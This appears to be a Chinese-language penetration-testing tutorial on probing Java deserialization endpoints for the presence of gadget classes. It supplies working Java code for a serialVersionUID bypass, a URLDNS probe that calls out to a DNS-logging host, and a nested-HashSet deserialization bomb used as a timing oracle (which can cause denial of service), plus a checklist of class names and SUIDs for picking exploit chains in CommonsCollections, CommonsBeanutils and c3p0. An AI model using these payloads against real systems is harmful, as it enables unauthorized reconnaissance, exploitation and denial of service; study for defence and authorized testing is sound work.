---
title: "class探测"
slug: qkcbig1e671knc0v
doc_id: 269010680
category: "代码审计"
path: "代码审计 / 利用链探测"
created: 2026-05-09 06:49
updated: 2026-05-21 08:39
words: 9782
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/qkcbig1e671knc0v
---
有时候，我们在黑盒测试环境下遇到了一个反序列化入口，测试许多gadget链都没有成功。由于没有报错信息，无法判断是何种原因导致的：

1. 没有gadget依赖的jar包
2. suid不一致
3. jar版本不在漏洞版本
4. gadget使用的class被过滤

我们需要一个通用的gadget来探测某个class是否存在，这样大部分问题就都可以解决。

# 解决serialVersionUID冲突问题
Java原生反序列化是会检测本地序列化class的serialVersionUID和服务器上的class SUID是否一致的，不一致就无法进行反序列化。

先看一下JDK是怎么检测SUID的：

```plain
// java.io.ObjectStreamClass#initNonProxy
void initNonProxy(ObjectStreamClass model,
                      Class<?> cl,
                      ClassNotFoundException resolveEx,
                      ObjectStreamClass superDesc)
throws InvalidClassException{
    // model是基于序列化数据构造的ObjectStreamClass对象
    suid = Long.valueOf(model.getSerialVersionUID());
    serializable = model.serializable;
    externalizable = model.externalizable;
    ......

    if (cl != null) {
        // 通过类名，基于当前运行环境构造的ObjectStreamClass
        localDesc = lookup(cl, true);
        ......
        // SUID检查条件：是否都或都没有实现了Serializable接口 && 不是数组类 && suid不相同
        if (serializable == localDesc.serializable &&
            !cl.isArray() &&
            suid.longValue() != localDesc.getSerialVersionUID())
        {
            throw new InvalidClassException(localDesc.name,
                "local class incompatible: " +
                "stream classdesc serialVersionUID = " + suid +
                ", local class serialVersionUID = " +
                localDesc.getSerialVersionUID());
        }
        ......
    }
    ......
}
```

不难看出，我们只需要绕过SUID检查条件中的三个判断的其中一个就可以了

我们可以动态生成一个不实现serialize接口的类进行序列化，这样的话如果服务器中的这个类实现了serialize接口，那么第一个条件就不成立可以直接绕过。如果服务器中的这个类没有实现serialize接口，那么两个类的SUID都是0L（没有实现serialize接口的类是没有SUID的），第三个条件不成立。

```plain
private static Class makeClass(String className) throws Exception {
        ClassPool classPool = ClassPool.getDefault();
        CtClass ctClass = classPool.makeClass(className);
        Class<?> clazz = ctClass.toClass();
        ctClass.defrost();
        return clazz;
        
    }
```

## 失败的构造
我们利用LinkedLIst包裹目标类和探测类(URLDNS)，如果服务器中存在这个类存在这个类，则会触发URLDNS，如果不存在则会触发ClassNotFoundException。

但经过测试，即使触发了ClassNotFoundException也会触发URLDNS。

```plain
import java.lang.reflect.Field;
import java.net.URL;
import java.util.HashMap;

public class URLDNS {

    public static Object getObject(String url) throws Exception {
        HashMap<Object, String> hashMap = new HashMap<>();
        URL u = new URL(url);
        Field field = u.getClass().getDeclaredField("hashCode");
        field.setAccessible(true);
        field.set(u, 123);
        hashMap.put(u, "test");
        field.set(u, -1);
        return hashMap;
    }

}
```

```plain
package moon5.fun;

import javassist.ClassPool;
import javassist.CtClass;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.util.Base64;
import java.util.LinkedList;

public class ClassGadget {
    public static void main(String[] args) throws Exception{
        LinkedList<Object> a = new LinkedList<>();
        a.add(makeClass("TargetClass"));
        a.add(URLDNS.getObject("http://b3db3ee5.log.dnslog.pp.ua."));

        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream os = new ObjectOutputStream(bos);
        os.writeObject(a);
        os.flush();
        os.close();
        System.out.println(Base64.getEncoder().encodeToString(bos.toByteArray()));
    }

    private static Class makeClass(String className) throws Exception {
        ClassPool classPool = ClassPool.getDefault();
        CtClass ctClass = classPool.makeClass(className);
        Class<?> clazz = ctClass.toClass();
        ctClass.defrost();
        return clazz;

    }

}

```

另起一个测试项目

```plain
public class Test {
    public static void main(String[] args) throws Exception {
        Scanner scanner = new Scanner(System.in);
        String baseStr = scanner.next();
        UnSerialze.UnSerFromBase(baseStr);
    }
}
```

**无目标类测试**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1778333704251-d0757e0f-5929-427f-82c7-0ddb87ba3023.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1778333715643-3f813459-79a3-45de-9c87-6bfdb3602d24.png)

**有目标类测试**

注意每次测试需要更换dns，防止因为缓存导致第二次解析不成功。并且测试类需要放在java目录下

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1778334144715-77379550-0ea2-49a2-857c-f41e158f34df.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1778334121983-19d3a1af-ac69-4bd2-bb95-7c4ca15cbd4b.png)



可以发现，不管服务器中存不存在都会触发dns解析，为什么呢？

调试发现ClassNotFoundException最终会被java.io.ObjectInputStream#readNonProxyDesc的try...catch捕捉。

```plain
readNonProxyDesc:1620, ObjectInputStream (java.io)
readClassDesc:1518, ObjectInputStream (java.io)
readOrdinaryObject:1774, ObjectInputStream (java.io)
readObject0:1351, ObjectInputStream (java.io)
readObject:371, ObjectInputStream (java.io)
UnSerFromBase:10, UnSerialze (moon5.fun)
main:9, Test (moon5.fun)
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1778482847914-867fdec8-83b6-4939-a89f-3a7c8fcf5773.png)

并不会打断反序列化下一个元素，会继续往下读取

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1778483256158-b5507096-5a22-4ff8-851f-d19967143589.png)

## URLDNS探测class
重新分析一下URLDNS这条链，在java.util.HashMap#readObject中，反序列化key-value时，如果value是一个不存在的class的话，就好报错退出for循环，URL对象作为key就不会被putVal到hashCode方法中，从而触发dns解析![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779258388736-aaba2039-5843-46e5-bb0d-ea57f4590446.png)

**完整探测gadget class**

```plain
package moon5.fun;

import javassist.ClassPool;
import javassist.CtClass;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.net.URL;
import java.util.HashMap;
import java.util.Scanner;

public class FindClassByDNS {
    public static void main(String[] args) throws Exception{

        Scanner scanner = new Scanner(System.in);
        String url = scanner.next();
        String className = scanner.next();

        HashMap<Object, Object> hashMap = new HashMap<>();
        URL u = new URL(url);
        Field field = u.getClass().getDeclaredField("hashCode");
        field.setAccessible(true);
        field.set(u, 1);
        hashMap.put(u, makeClass(className));
        field.set(u, -1);

        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream os = new ObjectOutputStream(bos);
        os.writeObject(hashMap);
        os.flush();
        os.close();
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(bos.toByteArray()));
        ois.readObject();
    }

    private static Class makeClass(String className) throws Exception {
        ClassPool classPool = ClassPool.getDefault();
        CtClass ctClass = classPool.makeClass(className);
        Class<?> clazz = ctClass.toClass();
        ctClass.defrost();
        return clazz;

    }

}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779260772048-0b0f9137-4867-4557-a0e8-08a279700fed.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779260784136-28f0c46d-67b1-450c-b8d5-959ce05aa5ae.png)

## 通过反序列化炸弹探测Class
如果目标环境无法出网或者无法进行dns解析，这个时候就无法通过DNSLOG进行探测了。

我们可以通过构造多层嵌套的set集合，让服务器的反序列化时间复杂度提高

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779268935300-ecede87d-dff3-4080-8628-c656e2c4e021.png)

根据这张图，我们来理一下思路。A.class是我们需要探测的类，将这个class塞进序列化数据里，再包装到一个多层嵌套的set集合里。

<font style="color:rgb(26, 28, 31);">这样一来，目标端反序列化时就会出现两种结果：</font>

+ <font style="color:rgb(26, 28, 31);">如果这个类名在目标 JVM 里能被解析，反序列化会继续往下走，进入那棵很贵的</font><font style="color:rgb(26, 28, 31);"> </font><font style="color:rgb(26, 28, 31);">HashSet</font><font style="color:rgb(26, 28, 31);"> </font><font style="color:rgb(26, 28, 31);">结构，于是明显变慢</font>
+ <font style="color:rgb(26, 28, 31);">如果这个类名不存在，反序列化会更早失败，后面那部分昂贵计算走不到，于是响应更快</font>

<font style="color:rgb(26, 28, 31);">为什会变慢？因为 </font><font style="color:rgb(26, 28, 31);">HashSet</font><font style="color:rgb(26, 28, 31);"> 的反序列化不是简单把字节读回来，它内部要重建哈希结构，而集合元素如果本身又是集合，就会递归算哈希。你这里塞的是“集合里面套集合”，而且还是这种共享菱形结构，于是很多子结构会被反复参与计算，成本增长很快。直觉上就是：深度每多一层，不是只多一点，而是会放大很多。</font>

****

**完整gadget**

```plain
package moon5.fun;

import javassist.ClassPool;
import javassist.CtClass;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.util.Base64;
import java.util.HashSet;
import java.util.Set;

public class FindClassByBomb {
    public static void main(String[] args) throws Exception{
        int depth = 28;
        String className = "org.springframework.boot.SpringApplication";

        Class clazz = makeClass(className);
        Set<Object> h = new HashSet<>();
        Set<Object> s1 = h;
        Set<Object> s2 = new HashSet<>();

        for (int i = 0; i < depth; i++) {
            Set<Object> t1 = new HashSet<>();
            Set<Object> t2 = new HashSet<>();

            t1.add(clazz);

            s1.add(t1);
            s1.add(t2);

            s2.add(t1);
            s2.add(t2);

            s1 = t1;
            s2 = t2;
        }
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream os = new ObjectOutputStream(bos);
        os.writeObject(h);
        os.flush();
        os.close();
        System.out.println(Base64.getEncoder().encodeToString(bos.toByteArray()));
    }

    private static Class makeClass(String className) throws Exception {
        ClassPool classPool = ClassPool.getDefault();
        CtClass ctClass = classPool.makeClass(className);
        Class<?> clazz = ctClass.toClass();
        ctClass.defrost();
        return clazz;

    }
}

```

深度一般在25到28之间，不能太大，否则会导致DOS。

我们来看一下效果，<font style="color:#080808;background-color:#ffffff;">SpringApplication类存在，延时93秒</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779269465706-74a56e38-3d9e-418a-ad78-e3fda3912264.png)

<font style="color:#080808;background-color:#ffffff;">SpringApplication666类不存在，不延时</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779269549234-7d5b9f2c-e6f4-43f0-a6ad-f481a82b2b21.png)



## 配合class checkList使用
要想在实战中使用，我们就需要事先去制作一份class的`checklist`备用。下面我通过diff maven中央仓库的统计的结果。最新的`checklist`和`gadget`都更新到`ysoserial-for-woodpecker`项目。

### CommonsCollections
必须存在类：org.apache.commons.collections.functors.ChainedTransformer

| **版本范围** | **漏洞版本** | **判断类** | **suid冲突** |
| :--- | :--- | :--- | :--- |
| >= 3.1 or = 20040616 | org.apache.commons.collections.list.TreeList | 是 | 无 |
| >= 3.2.2 | org.apache.commons.collections.functors.FunctorUtils$1 | 否 | 无 |


### CommonsCollections4
必须存在类：org.apache.commons.collections4.comparators.TransformingComparator

| **版本范围** | **漏洞版本** | **判断类** | **suid冲突** |
| :--- | :--- | :--- | :--- |
| >= 4.1 | 否 | 存在org.apache.commons.collections4.FluentIterable | 无 |
| 4.0 | 否 | 不存在org.apache.commons.collections4.FluentIterable | 无 |


### CommonsBeanutils
必须存在类：org.apache.commons.beanutils.BeanComparator

| **版本范围** | **漏洞版本** | **判断类** | **suid冲突** |
| :--- | :--- | :--- | :--- |
| >= 1.9.0 | 是 | 存在org.apache.commons.beanutils.BeanIntrospector | org.apache.commons.beanutils.BeanComparator -2044202215314119608 |
| 1.7.0 <= <= 1.8.3 | 是 | 存在org.apache.commons.collections.Buffer | org.apache.commons.beanutils.BeanComparator -3490850999041592962 |
| >= 1.6 or = 20030211.134440 | 是 | 存在org.apache.commons.beanutils.ConstructorUtils | org.apache.commons.beanutils.BeanComparator 2573799559215537819 |
| >= 1.5 or 20021128.082114 > 1.4.1 | 是 | 存在org.apache.commons.beanutils.BeanComparator | org.apache.commons.beanutils.BeanComparator 5123381023979609048 |


### c3p0
必须存在类：com.mchange.v2.c3p0.PoolBackedDataSource

| **版本范围** | **漏洞版本** | **判断类** | **suid冲突** |
| :--- | :--- | :--- | :--- |
| 0.9.5-pre9 ～ 0.9.5.5 | 是 | 存在com.mchange.v2.c3p0.test.AlwaysFailDataSource | com.mchange.v2.c3p0.PoolBackedDataSource -2440162180985815128 |
| 0.9.2-pre2-RELEASE ~ 0.9.5-pre8 | 是 | 不存在com.mchange.v2.c3p0.test.AlwaysFailDataSource | com.mchange.v2.c3p0.PoolBackedDataSource 7387108436934414104 |


以c3p0为例子，我们判断的步骤应该是

1. 第一步判断`com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase`是否存在，若存在C3P0可用
2. 第二步判断`com.mchange.v2.c3p0.test.AlwaysFailDataSource`是否存在，存在说明是高版本，suid切换`-2440162180985815128`。否则切换`7387108436934414104`
